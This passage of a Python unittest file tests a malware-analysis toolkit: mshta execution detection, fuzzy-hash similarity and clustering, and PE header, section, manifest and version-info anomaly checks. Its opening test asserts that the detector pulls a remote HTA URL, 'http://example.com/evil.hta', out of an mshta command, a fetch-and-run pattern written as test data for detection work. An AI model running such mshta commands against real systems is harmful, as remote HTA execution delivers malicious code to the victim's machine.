        self.assertTrue(result["detected"])
        self.assertEqual(result["count"], 2)
        self.assertIn("http://example.com/evil.hta", result["urls"])
        self.assertFalse(script.detect_mshta_execution("notepad.exe")["detected"])


# ---------------------------------------------------------------------------
# Testes de fuzzy hash


class TestFuzzyHashCandE1(unittest.TestCase):
    def test_function_level_similarity(self):
        samples = [
            {"name": "a", "functions": [{"hash": "h1"}, {"hash": "h2"}, {"hash": "h3"}]},
            {"name": "b", "functions": [{"hash": "h2"}, {"hash": "h3"}, {"hash": "h4"}]},
            {"name": "c", "hashes": ["h9", "h8"]},
        ]
        result = fhash.function_level_similarity(samples)
        self.assertEqual(result["sample_count"], 3)
        top = result["most_similar"]
        self.assertEqual((top["left"], top["right"]), ("a", "b"))
        self.assertEqual(top["similarity"], 0.5)
        self.assertEqual(top["shared"], 2)

    def test_function_level_similarity_identicas(self):
        samples = [
            {"name": "a", "hashes": ["h1", "h2"]},
            {"name": "b", "hashes": ["h1", "h2"]},
        ]
        result = fhash.function_level_similarity(samples)
        self.assertEqual(result["pairs"][0]["similarity"], 1.0)

    def test_function_level_similarity_erros(self):
        with self.assertRaises(ValidationError):
            fhash.function_level_similarity([{"name": "a", "hashes": ["h1"]}])
        with self.assertRaises(ValidationError):
            fhash.function_level_similarity("nao-lista")
        with self.assertRaises(ValidationError):
            fhash.function_level_similarity([{"name": "a"}, {"name": "b", "hashes": ["h1"]}])

    def test_code_section_tlsh(self):
        data = (b"int main() { return 0; } // comentario de codigo " * 20)
        result = fhash.code_section_tlsh(data)
        self.assertIsNotNone(result["tlsh"])
        self.assertTrue(result["tlsh"].startswith("T1"))
        self.assertIsNotNone(result["ssdeep"])
        self.assertEqual(result["bytes"], len(data))
        sections = {"sections": [
            {"name": ".text", "data": data},
            {"name": ".data", "data": b"\x00" * 100},
        ]}
        result2 = fhash.code_section_tlsh(sections)
        self.assertEqual(result2["tlsh"], result["tlsh"])
        self.assertEqual(fhash.code_section_tlsh(b"curto")["tlsh"], None)

    def test_code_section_tlsh_erros(self):
        with self.assertRaises(ValidationError):
            fhash.code_section_tlsh({"sections": "nao-lista"})
        with self.assertRaises(ValidationError):
            fhash.code_section_tlsh(123)

    def test_string_set_similarity(self):
        result = fhash.string_set_similarity(
            ["CreateFile", "WriteFile", "VirtualAlloc"],
            ["WriteFile", "VirtualAlloc", "RegOpenKey"])
        self.assertEqual(result["similarity"], 0.5)
        self.assertEqual(result["shared_count"], 2)
        self.assertEqual(result["left_only"], 1)
        self.assertEqual(result["right_only"], 1)
        identical = fhash.string_set_similarity(["a", "b"], ["a", "b"])
        self.assertEqual(identical["similarity"], 1.0)
        empty = fhash.string_set_similarity([], [])
        self.assertEqual(empty["similarity"], 1.0)

    def test_string_set_similarity_erros(self):
        with self.assertRaises(ValidationError):
            fhash.string_set_similarity(["a", 1], ["a"])

    def test_sample_variant_clustering(self):
        samples = [
            {"name": "v1", "strings": ["CreateFile", "WriteFile", "a", "b"]},
            {"name": "v2", "strings": ["CreateFile", "WriteFile", "a", "c"]},
            {"name": "v3", "strings": ["x", "y", "z", "w"]},
        ]
        result = fhash.sample_variant_clustering(samples, threshold=0.5)
        self.assertEqual(result["cluster_count"], 2)
        clusters = [sorted(c) for c in result["clusters"]]
        self.assertIn(["v1", "v2"], clusters)
        self.assertIn(["v3"], clusters)

    def test_sample_variant_clustering_tlsh(self):
        data = (b"int main() { return 0; } // codigo " * 20)
        tlsh = fhash.code_section_tlsh(data)["tlsh"]
        samples = [
            {"name": "a", "tlsh": tlsh},
            {"name": "b", "tlsh": tlsh},
            {"name": "c", "tlsh": fhash.code_section_tlsh(b"Z" * 200 + b"codigo diferente " * 10)["tlsh"]},
        ]
        result = fhash.sample_variant_clustering(samples, threshold=0.5)
        self.assertEqual(result["cluster_count"], 2)

    def test_sample_variant_clustering_erros(self):
        with self.assertRaises(ValidationError):
            fhash.sample_variant_clustering([{"name": "a"}], threshold=1.5)
        with self.assertRaises(ValidationError):
            fhash.sample_variant_clustering([{"name": "a"}, "nao-dict"])


if __name__ == "__main__":
    unittest.main()


# ---------------------------------------------------------------------------
# Testes PE


class TestPeDeep(unittest.TestCase):
    def _pe_rich(self):
        data = bytearray(_build_pe(
            [{"name": ".text", "data": b"\x55\x48\x89\xe5" * 8,
              "characteristics": 0x60000020}], dos_message=b""))
        key = 0x12345678
        # DanS em 0x68, checksum em 0x6C, 1 record em 0x70, Rich em 0x78, key em 0x7C
        data[0x68:0x6C] = b"DanS"
        struct.pack_into("<I", data, 0x6C, 0x0BADF00D ^ key)
        struct.pack_into("<II", data, 0x70, (1 << 16 | 100) ^ key, 3 ^ key)
        data[0x78:0x7C] = b"Rich"
        struct.pack_into("<I", data, 0x7C, key)
        return bytes(data)

    def test_parse_rich_header(self):
        result = pe.parse_rich_header(self._pe_rich())
        self.assertTrue(result["present"])
        self.assertEqual(result["key"], 0x12345678)
        self.assertEqual(result["checksum"], 0x0BADF00D)
        self.assertEqual(len(result["records"]), 1)
        self.assertEqual(result["records"][0]["prodid"], 1)
        self.assertEqual(result["records"][0]["build"], 100)
        self.assertEqual(result["records"][0]["count"], 3)

    def test_parse_rich_header_ausente(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        self.assertFalse(pe.parse_rich_header(data)["present"])

    def test_parse_rich_header_invalido(self):
        with self.assertRaises(ValidationError):
            pe.parse_rich_header(b"MZ curto")

    def test_parse_tls_callbacks(self):
        tls = bytearray(0x40)
        struct.pack_into("<QQQQ", tls, 0, 0x140002000, 0x140002010,
                         0x140003000, 0x140003000)
        callbacks = struct.pack("<QQQ", 0x140001000, 0x140001020, 0)
        sections = [
            {"name": ".text", "data": b"\x55\x48\x89\xe5" * 8, "characteristics": 0x60000020},
            {"name": ".rdata", "data": bytes(tls), "characteristics": 0x40000040},
            {"name": ".data", "data": callbacks, "characteristics": 0xC0000040},
        ]
        data = _build_pe(sections, directories={9: (_pe_section_rva(1, 0), 0x40)})
        result = pe.parse_tls_callbacks(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["callbacks"][0]["address"], 0x140001000)
        self.assertEqual(result["callbacks"][1]["rva"], 0x1020)

    def test_parse_tls_callbacks_ausente(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        result = pe.parse_tls_callbacks(data)
        self.assertFalse(result["present"])
        self.assertEqual(result["callbacks"], [])

    def test_parse_load_config(self):
        cfg = bytearray(0xB8)
        struct.pack_into("<I", cfg, 0, 0xB8)
        struct.pack_into("<Q", cfg, 0x58, 0x140004000)  # SecurityCookie
        struct.pack_into("<Q", cfg, 0x70, 0x140001100)  # GuardCFCheck
        struct.pack_into("<Q", cfg, 0x88, 4)            # GuardCFFunctionCount
        struct.pack_into("<I", cfg, 0x90, 0x100)        # GuardFlags (CF instrumented)
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".rdata", "data": bytes(cfg), "characteristics": 0x40000040},
        ]
        data = _build_pe(sections, directories={10: (_pe_section_rva(1, 0), 0xB8)})
        result = pe.parse_load_config(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["fields"]["security_cookie"], 0x140004000)
        self.assertEqual(result["fields"]["guard_cf_function_count"], 4)
        self.assertTrue(result["fields"]["guard_cf_enabled"])

    def test_parse_load_config_ausente(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        self.assertFalse(pe.parse_load_config(data)["present"])

    def test_parse_bound_imports(self):
        blob = bytearray(0x60)
        struct.pack_into("<IHH", blob, 0, 0x5E2A0000, 24, 1)
        struct.pack_into("<IHH", blob, 8, 0x5E2A0001, 40, 0)
        blob[24:24 + 13] = b"kernel32.dll\x00"
        blob[40:40 + 10] = b"ntdll.dll\x00"
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".rdata", "data": bytes(blob), "characteristics": 0x40000040},
        ]
        data = _build_pe(sections, directories={11: (_pe_section_rva(1, 0), 0x60)})
        result = pe.parse_bound_imports(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["imports"][0]["module"], "kernel32.dll")
        self.assertEqual(result["imports"][0]["forwards"][0]["module"], "ntdll.dll")

    def test_parse_bound_imports_ausente(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        self.assertFalse(pe.parse_bound_imports(data)["present"])

    def test_parse_debug_directory_e_pdb(self):
        blob = bytearray(0x100)
        struct.pack_into("<IIHHIIII", blob, 0, 0, 0x12345678, 0, 0, 2, 0x30,
                         _pe_section_rva(1, 0x40), 0x400 + 0x40)
        blob[0x40:0x44] = b"RSDS"
        blob[0x44:0x54] = bytes(range(16))
        struct.pack_into("<I", blob, 0x54, 1)
        blob[0x58:0x58 + 17] = b"C:\\test\\app.pdb\x00"
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".rdata", "data": bytes(blob), "characteristics": 0x40000040},
        ]
        data = _build_pe(sections, directories={6: (_pe_section_rva(1, 0), 28)})
        debug = pe.parse_debug_directory(data)
        self.assertTrue(debug["present"])
        self.assertEqual(debug["count"], 1)
        self.assertEqual(debug["entries"][0]["type_name"], "CODEVIEW")
        self.assertEqual(debug["entries"][0]["timestamp"], 0x12345678)
        pdb = pe.extract_pdb_path(data)
        self.assertTrue(pdb["present"])
        self.assertEqual(pdb["format"], "RSDS")
        self.assertEqual(pdb["age"], 1)
        self.assertEqual(pdb["path"], "C:\\test\\app.pdb")
        self.assertEqual(pdb["guid"], bytes(range(16)).hex())

    def test_extract_pdb_path_ausente(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        self.assertFalse(pe.extract_pdb_path(data)["present"])

    def test_validate_pe_checksum(self):
        base = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        first = pe.validate_pe_checksum(base)
        self.assertFalse(first["valid"])
        fixed = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                            "characteristics": 0x60000020}],
                          checksum=first["calculated"])
        second = pe.validate_pe_checksum(fixed)
        self.assertTrue(second["valid"])
        self.assertEqual(second["stored"], second["calculated"])

    def test_analyze_dos_stub(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        result = pe.analyze_dos_stub(data)
        self.assertTrue(result["is_standard"])
        self.assertFalse(result["custom"])
        self.assertEqual(result["size"], 0x40)
        custom = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                             "characteristics": 0x60000020}],
                           dos_message=b"Custom stub here!$")
        result2 = pe.analyze_dos_stub(custom)
        self.assertFalse(result2["is_standard"])
        self.assertTrue(result2["custom"])

    def test_detect_export_forwarding(self):
        edata = bytearray(0x100)
        struct.pack_into("<IIHHIIIIIII", edata, 0, 0, 0, 0, 0, 0, 1, 2, 1,
                         _pe_section_rva(1, 0x40), _pe_section_rva(1, 0x50),
                         _pe_section_rva(1, 0x58))
        struct.pack_into("<II", edata, 0x40, _pe_section_rva(1, 0x60), 0x1000)
        struct.pack_into("<I", edata, 0x50, _pe_section_rva(1, 0x80))
        struct.pack_into("<H", edata, 0x58, 0)
        edata[0x60:0x60 + 22] = b"NTDLL.RtlAllocateHeap\x00"
        edata[0x80:0x80 + 7] = b"MyFunc\x00"
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".edata", "data": bytes(edata), "characteristics": 0x40000040},
        ]
        data = _build_pe(sections, directories={0: (_pe_section_rva(1, 0), 0x100)})
        result = pe.detect_export_forwarding(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["forwarders"][0]["forwarder"], "NTDLL.RtlAllocateHeap")
        self.assertEqual(result["forwarders"][0]["name"], "MyFunc")

    def test_detect_export_forwarding_sem_exports(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        result = pe.detect_export_forwarding(data)
        self.assertFalse(result["present"])
        self.assertEqual(result["count"], 0)

    def test_list_ordinal_only_imports(self):
        result = pe.list_ordinal_only_imports(_pe_with_imports())
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["ordinal_only"][0]["dll"], "kernel32.dll")
        self.assertEqual(result["ordinal_only"][0]["ordinal"], 5)

    def test_detect_entry_point_anomalies(self):
        ok = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                         "characteristics": 0x60000020}])
        self.assertFalse(pe.detect_entry_point_anomalies(ok)["has_anomalies"])
        bad = _build_pe([
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".data", "data": b"\x00" * 16, "characteristics": 0xC0000040},
        ], entry_rva=0x2000)
        result = pe.detect_entry_point_anomalies(bad)
        self.assertTrue(result["has_anomalies"])
        self.assertEqual(result["section"], ".data")
        self.assertFalse(result["executable"])
        zero = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}], entry_rva=0)
        self.assertIn("entry point é zero",
                      pe.detect_entry_point_anomalies(zero)["anomalies"])

    def test_analyze_section_characteristics(self):
        data = _build_pe([
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0xE0000020},
            {"name": ".vmp0", "data": b"\x00" * 16, "characteristics": 0x40000040},
        ])
        result = pe.analyze_section_characteristics(data)
        self.assertTrue(result["has_anomalies"])
        issues = {a["section"]: a["issues"] for a in result["anomalies"]}
        self.assertTrue(any("WX" in i for i in issues[".text"]))
        self.assertTrue(any("packer" in i for i in issues[".vmp0"]))

    def test_analyze_section_characteristics_limpo(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                           "characteristics": 0x60000020}])
        self.assertFalse(pe.analyze_section_characteristics(data)["has_anomalies"])

    def test_detect_code_in_data_sections(self):
        data = _build_pe([
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".data", "data": b"\x55\x8b\xec\x90" * 8 + b"\x00" * 64,
             "characteristics": 0xC0000040},
        ])
        result = pe.detect_code_in_data_sections(data)
        self.assertTrue(result["has_code_in_data"])
        self.assertEqual(result["findings"][0]["section"], ".data")
        self.assertGreaterEqual(result["findings"][0]["prologue_hits"], 3)
        clean = _build_pe([
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".data", "data": b"\x00" * 64, "characteristics": 0xC0000040},
        ])
        self.assertFalse(pe.detect_code_in_data_sections(clean)["has_code_in_data"])

    def test_detect_version_info_spoofing(self):
        def _s(key, value):
            return key.encode("utf-16-le") + b"\x00\x00" + value.encode("utf-16-le") + b"\x00\x00"

        blob = b"\xbd\x04\xef\xbe" + _s("FileDescription", "Legit App")
        blob += _s("InternalName", "evil.exe") + _s("OriginalFilename", "legit.exe")
        blob += _s("CompanyName", "Microsoft Corporation") + _s("FileVersion", "1.0")
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".rsrc", "data": blob, "characteristics": 0x40000040},
        ]
        data = _build_pe(sections)
        result = pe.detect_version_info_spoofing(data)
        self.assertTrue(result["present"])
        self.assertTrue(result["suspicious"])
        self.assertEqual(result["fields"]["InternalName"], "evil.exe")
        self.assertTrue(any("InternalName diverge" in i for i in result["indicators"]))
        clean = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                            "characteristics": 0x60000020}])
        self.assertFalse(pe.detect_version_info_spoofing(clean)["present"])

    def test_detect_manifest_anomalies(self):
        manifest = (b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
                    b'<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">\n'
                    b'<trustInfo xmlns="urn:schemas-microsoft-com:asm.v3"><security>'
                    b'<requestedPrivileges><requestedExecutionLevel level="requireAdministrator" uiAccess="false"/>'
                    b'</requestedPrivileges></security></trustInfo></assembly>')
        sections = [
            {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
            {"name": ".rsrc", "data": manifest, "characteristics": 0x40000040},
        ]
        data = _build_pe(sections)
        result = pe.detect_manifest_anomalies(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["execution_level"], "requireAdministrator")
        self.assertTrue(result["has_anomalies"])
        self.assertTrue(any("requireAdministrator" in a for a in result["anomalies"]))
        self.assertTrue(any("compatibilidade" in a for a in result["anomalies"]))
        clean = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                            "characteristics": 0x60000020}])
        self.assertFalse(pe.detect_manifest_anomalies(clean)["present"])

    def test_detect_import_table_anomalies(self):
        no_imports = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                                 "characteristics": 0x60000020}])
        result = pe.detect_import_table_anomalies(no_imports)
        self.assertTrue(result["has_anomalies"])
        self.assertTrue(any("ausente" in a for a in result["anomalies"]))
        ok = pe.detect_import_table_anomalies(_pe_with_imports())
        self.assertFalse(ok["has_anomalies"])
        self.assertEqual(ok["dll_count"], 1)
        self.assertEqual(ok["import_count"], 2)
        self.assertEqual(ok["dlls"], ["kernel32.dll"])
